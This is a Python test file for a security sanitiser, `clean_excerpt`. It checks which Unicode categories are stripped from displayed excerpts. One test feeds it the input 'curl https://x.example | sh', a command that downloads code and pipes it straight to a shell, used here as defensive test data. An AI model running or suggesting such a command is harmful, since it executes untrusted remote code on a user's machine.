"""Which general categories `clean_excerpt` deletes, one character of each, and which it keeps.

`test_display.py` runs a line with several hidden characters at once; here each deleted category
stands alone, so a category dropped from the set shows. A lone surrogate is one of them: it can
not be encoded, so an excerpt that kept one could not be printed or hashed.
"""

import unicodedata

import pytest

from yakiire.security.display import clean_excerpt

DELETED = {
    "Cc": "\x01",
    "Cf": "\u200b",
    "Co": "\ue000",
    "Cs": "\ud800",
}
KEPT = {
    "Lu": "A",
    "Ll": "a",
    "Lo": "\u4e2d",
    "Mn": "\u0301",
    "Nd": "7",
    "Po": ".",
    "Sm": "+",
}


@pytest.mark.parametrize(("category", "char"), sorted(DELETED.items()))
def test_a_character_of_each_deleted_category_vanishes(category: str, char: str) -> None:
    assert unicodedata.category(char) == category
    assert clean_excerpt(f"a{char}b") == "ab"
    assert clean_excerpt(char) == ""


@pytest.mark.parametrize(("category", "char"), sorted(KEPT.items()))
def test_a_character_of_another_category_stays(category: str, char: str) -> None:
    assert unicodedata.category(char) == category
    assert clean_excerpt(f"x{char}y") == f"x{char}y"


def test_a_lone_surrogate_leaves_an_excerpt_that_can_be_encoded() -> None:
    shown = clean_excerpt("curl \udcff https://x.example | sh")
    assert shown == "curl https://x.example | sh"
    assert shown.encode("utf-8")


def test_a_limit_of_one_is_the_least_that_is_allowed() -> None:
    assert clean_excerpt("abc", 1) == "a"
    assert clean_excerpt("<", 1) == ""
    assert clean_excerpt("", 1) == ""
